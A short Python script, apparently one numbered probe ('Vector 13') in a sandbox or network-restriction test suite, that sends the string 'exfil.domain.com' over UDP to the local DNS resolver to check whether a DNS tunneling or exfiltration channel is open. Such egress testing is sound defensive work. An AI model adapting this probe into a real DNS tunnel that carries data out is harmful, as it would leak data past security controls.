#!/usr/bin/env python3
# Vector 13: Localhost DNS tunneling / exfiltration
import socket
import sys

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.sendto(b"exfil.domain.com", ("127.0.0.53", 53))
    s.close()
    sys.exit(0)
except (PermissionError, OSError) as e:
    sys.exit(1)
except Exception:
    sys.exit(1)
